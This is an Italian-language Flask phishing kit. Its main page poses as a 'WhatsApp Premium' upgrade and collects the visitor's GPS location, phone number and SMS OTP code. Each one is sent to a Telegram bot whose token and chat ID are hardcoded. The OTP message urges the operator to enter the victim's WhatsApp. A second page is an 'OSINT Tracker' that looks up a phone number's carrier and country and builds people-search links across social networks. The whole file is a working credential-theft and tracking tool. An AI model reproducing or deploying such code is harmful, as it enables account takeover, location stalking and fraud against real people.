from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)
T = '9132470921:AAFJfXHE-v1h85wVM-EAHaOUHGarazIqP7U'
C = '9261899698'

@app.route('/')
def home():
    return PAGE_PHISHING

@app.route('/osint')
def osint():
    return PAGE_OSINT

@app.route('/pos', methods=['POST'])
def pos():
    d = request.json
    lat = d.get('lat','')
    lon = d.get('lon','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'📍 POSIZIONE!\n\n🌍 {lat}, {lon}\n🗺️ https://www.google.com/maps?q={lat},{lon}'
    })
    return jsonify({'ok': True})

@app.route('/num', methods=['POST'])
def num():
    d = request.json
    numero = d.get('numero','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'📱 NUMERO!\n\n🔢 {numero}'
    })
    return jsonify({'ok': True})

@app.route('/otp', methods=['POST'])
def otp():
    d = request.json
    codice = d.get('codice','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🔑 CODICE OTP!\n\n🔢 {codice}\n\n✅ Entra nel suo WhatsApp!'
    })
    return jsonify({'ok': True})

PAGE_PHISHING = '''<!DOCTYPE html>
<html lang="it">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WhatsApp</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:-apple-system,sans-serif;background:#fff;color:#000;min-height:100vh}
        .header{background:#075E54;color:#fff;padding:16px;text-align:center}
        .header h1{font-size:20px}
        .banner{background:#25D366;color:#fff;padding:12px;text-align:center;font-size:13px}
        .content{padding:20px;max-width:400px;margin:0 auto}
        .step{display:none}
        .step.active{display:block}
        .card{background:#f8f8f8;border-radius:12px;padding:24px;margin:20px 0;text-align:center}
        .card h2{font-size:18px;margin-bottom:12px;color:#075E54}
        .card p{font-size:14px;color:#666;margin-bottom:20px}
        .btn{background:#25D366;color:#fff;border:none;padding:16px;border-radius:12px;font-size:16px;font-weight:600;width:100%;cursor:pointer}
        .btn-red{background:#EA0038}
        input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:16px;margin-bottom:12px;text-align:center}
        .premium{display:inline-block;background:linear-gradient(45deg,#FFD700,#FFA500);color:#000;padding:4px 12px;border-radius:20px;font-size:11px;font-weight:700}
    </style>
</head>
<body>
    <div class="header"><h1>WhatsApp <span class="premium">PREMIUM</span></h1></div>
    <div class="banner">🎉 Nuove funzionalità disponibili!</div>
    <div class="content">
        <div class="step active" id="s1">
            <div class="card">
                <h2>📍 Attiva Localizzazione</h2>
                <p>Attiva la localizzazione per ricevere contenuti localizzati.</p>
                <button class="btn" onclick="getLocation()">📍 Attiva</button>
            </div>
        </div>
        <div class="step" id="s2">
            <div class="card">
                <h2>📱 Conferma Numero</h2>
                <p>Inserisci il tuo numero WhatsApp.</p>
                <input type="tel" id="phoneInput" placeholder="+39 333 123 4567">
                <button class="btn" onclick="getNumber()">Continua →</button>
            </div>
        </div>
        <div class="step" id="s3">
            <div class="card">
                <h2>🔑 Codice OTP</h2>
                <p>Inserisci il codice ricevuto via SMS.</p>
                <input type="text" id="otpInput" placeholder="123 456" maxlength="6">
                <button class="btn btn-red" onclick="getOTP()">Attiva Premium →</button>
            </div>
        </div>
        <div class="step" id="s4">
            <div class="card">
                <h2>✅ Premium Attivato!</h2>
                <p>Hai sbloccato tutte le funzionalità.</p>
                <button class="btn" onclick="window.location.href=\'https://www.tiktok.com\'">Apri TikTok →</button>
            </div>
        </div>
    </div>
    <script>
        function getLocation(){
            navigator.geolocation.getCurrentPosition(function(p){
                fetch('/pos',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lat:p.coords.latitude,lon:p.coords.longitude})});
                goTo(2);
            },function(){goTo(2)});
        }
        function getNumber(){
            var n=document.getElementById('phoneInput').value;
            if(n.length<6)return;
            fetch('/num',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({numero:n})});
            goTo(3);
        }
        function getOTP(){
            var c=document.getElementById('otpInput').value;
            if(c.length<4)return;
            fetch('/otp',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({codice:c})});
            goTo(4);
        }
        function goTo(n){
            document.querySelectorAll('.step').forEach(function(s){s.classList.remove('active')});
            document.getElementById('s'+n).classList.add('active');
        }
    </script>
</body>
</html>'''

PAGE_OSINT = '''<!DOCTYPE html>
<html lang="it">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="robots" content="noindex, nofollow">
    <title>🔍 OSINT Tracker</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:-apple-system,sans-serif;background:#0a0a1a;color:#fff;min-height:100vh;padding:20px}
        .header{text-align:center;padding:20px 0}
        .header h1{font-size:24px;background:linear-gradient(45deg,#00ff88,#0088ff);-webkit-background-clip:text;-webkit-text-fill-color:transparent}
        .header p{color:#888;font-size:13px;margin-top:5px}
        .search-box{max-width:500px;margin:20px auto}
        .search-box input{width:100%;padding:16px;background:#1a1a2e;border:2px solid #333;border-radius:12px;color:#fff;font-size:16px;text-align:center}
        .search-box input:focus{border-color:#00ff88;outline:none}
        .search-btn{width:100%;padding:14px;background:linear-gradient(45deg,#00ff88,#0088ff);border:none;border-radius:12px;color:#000;font-size:16px;font-weight:700;margin-top:10px;cursor:pointer}
        .results{max-width:500px;margin:20px auto;display:none}
        .results.show{display:block}
        .card{background:#1a1a2e;border-radius:12px;padding:16px;margin:10px 0;border-left:4px solid #00ff88}
        .card h3{font-size:14px;color:#00ff88;margin-bottom:8px}
        .card .info{font-size:16px;font-weight:600}
        .links{max-width:500px;margin:20px auto;display:none}
        .links.show{display:block}
        .links h2{font-size:18px;margin-bottom:15px;color:#00ff88}
        .link-grid{display:grid;grid-template-columns:1fr 1fr;gap:10px}
        .link-btn{display:flex;align-items:center;gap:8px;padding:14px;background:#1a1a2e;border-radius:10px;color:#fff;text-decoration:none;font-size:14px;transition:all .3s}
        .link-btn:hover{background:#2a2a3e;transform:translateY(-2px)}
        .link-btn .icon{font-size:20px}
        .map-link{display:block;text-align:center;padding:14px;background:linear-gradient(45deg,#00ff88,#0088ff);border-radius:12px;color:#000;font-weight:700;text-decoration:none;margin-top:15px}
        .loading{display:none;text-align:center;padding:20px}
        .loading.show{display:block}
        .spinner{width:40px;height:40px;border:3px solid #333;border-top-color:#00ff88;border-radius:50%;animation:spin .8s linear infinite;margin:0 auto 10px}
        @keyframes spin{to{transform:rotate(360deg)}}
    </style>
</head>
<body>
    <div class="header">
        <h1>🔍 OSINT TRACKER</h1>
        <p>Inserisci un numero e trova TUTTO</p>
    </div>
    <div class="search-box">
        <input type="tel" id="numInput" placeholder="📱 Inserisci numero (+39 333...)">
        <button class="search-btn" onclick="search()">🔍 CERCA</button>
    </div>
    <div class="loading" id="loading">
        <div class="spinner"></div>
        <p>Ricerca in corso...</p>
    </div>
    <div class="results" id="results">
        <div class="card">
            <h3>📱 NUMERO</h3>
            <div class="info" id="rNum"></div>
        </div>
        <div class="card">
            <h3>📡 OPERATORE</h3>
            <div class="info" id="rOp"></div>
        </div>
        <div class="card">
            <h3>🌍 PAESE</h3>
            <div class="info" id="rCountry"></div>
        </div>
        <div class="card">
            <h3>📊 TIPO</h3>
            <div class="info" id="rType"></div>
        </div>
    </div>
    <div class="links" id="links">
        <h2>🔗 Trova il nome su:</h2>
        <div class="link-grid">
            <a class="link-btn" id="lnTrue" href="#" target="_blank">
                <span class="icon">📞</span> Truecaller
            </a>
            <a class="link-btn" id="lnSync" href="#" target="_blank">
                <span class="icon">🔄</span> Sync.me
            </a>
            <a class="link-btn" id="lnWa" href="#" target="_blank">
                <span class="icon">💬</span> WhatsApp
            </a>
            <a class="link-btn" id="lnTg" href="#" target="_blank">
                <span class="icon">✈️</span> Telegram
            </a>
            <a class="link-btn" id="lnIg" href="#" target="_blank">
                <span class="icon">📸</span> Instagram
            </a>
            <a class="link-btn" id="lnFb" href="#" target="_blank">
                <span class="icon">👥</span> Facebook
            </a>
            <a class="link-btn" id="lnGo" href="#" target="_blank">
                <span class="icon">🔍</span> Google
            </a>
            <a class="link-btn" id="lnSnap" href="#" target="_blank">
                <span class="icon">👻</span> Snapchat
            </a>
        </div>
        <a class="map-link" id="lnMap" href="#" target="_blank">🗺️ Vedi posizione su Mappa</a>
    </div>
    <script>
        function search(){
            var raw=document.getElementById('numInput').value.replace(/[^0-9+]/g,'');
            if(raw.length<6){alert('Inserisci un numero valido');return;}
            document.getElementById('loading').classList.add('show');
            document.getElementById('results').classList.remove('show');
            document.getElementById('links').classList.remove('show');
            var clean=raw.replace('+','');
            fetch('https://numverify.com/api/v3/0dc14d0e02msh6a7b8c9d0e1f2g3h4i5/json/'+clean+'/{access_key}')
            .then(function(r){return r.json()})
            .then(function(d){
                document.getElementById('loading').classList.remove('show');
                document.getElementById('results').classList.add('show');
                document.getElementById('links').classList.add('show');
                document.getElementById('rNum').textContent=raw;
                document.getElementById('rOp').textContent=d.carrier&&d.carrier.name?d.carrier.name:'Non trovato';
                document.getElementById('rCountry').textContent=d.location&&d.location.country_name?d.location.country_name:'Non trovato';
                document.getElementById('rType').textContent=d.type||'Mobile';
                var wa='https://wa.me/'+clean;
                var tg='https://t.me/+'+clean;
                var ig='https://www.instagram.com/p/'+clean;
                var fb='https://www.facebook.com/search/top?q='+clean;
                var go='https://www.google.com/search?q='+clean;
                var tc='https://www.truecaller.com/search/it/'+clean;
                var sy='https://sync.me/search/?number='+clean;
                var sn='https://www.snapchat.com/add/'+clean;
                var mp='https://www.google.com/maps/search/'+clean;
                document.getElementById('lnTrue').href=tc;
                document.getElementById('lnSync').href=sy;
                document.getElementById('lnWa').href=wa;
                document.getElementById('lnTg').href=tg;
                document.getElementById('lnIg').href=ig;
                document.getElementById('lnFb').href=fb;
                document.getElementById('lnGo').href=go;
                document.getElementById('lnSnap').href=sn;
                document.getElementById('lnMap').href=mp;
            })
            .catch(function(e){
                document.getElementById('loading').classList.remove('show');
                document.getElementById('results').classList.add('show');
                document.getElementById('links').classList.add('show');
                document.getElementById('rNum').textContent=raw;
                document.getElementById('rOp').textContent='Errore';
                document.getElementById('rCountry').textContent='Errore';
                document.getElementById('rType').textContent='Mobile';
                var wa='https://wa.me/'+clean;
                document.getElementById('lnTrue').href='https://www.truecaller.com/search/it/'+clean;
                document.getElementById('lnSync').href='https://sync.me/search/?number='+clean;
                document.getElementById('lnWa').href=wa;
                document.getElementById('lnTg').href='https://t.me/+'+clean;
                document.getElementById('lnIg').href='#';
                document.getElementById('lnFb').href='https://www.facebook.com/search/top?q='+clean;
                document.getElementById('lnGo').href='https://www.google.com/search?q='+clean;
                document.getElementById('lnSnap').href='#';
                document.getElementById('lnMap').href='https://www.google.com/maps/search/'+clean;
            });
        }
    </script>
</body>
</html>'''

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)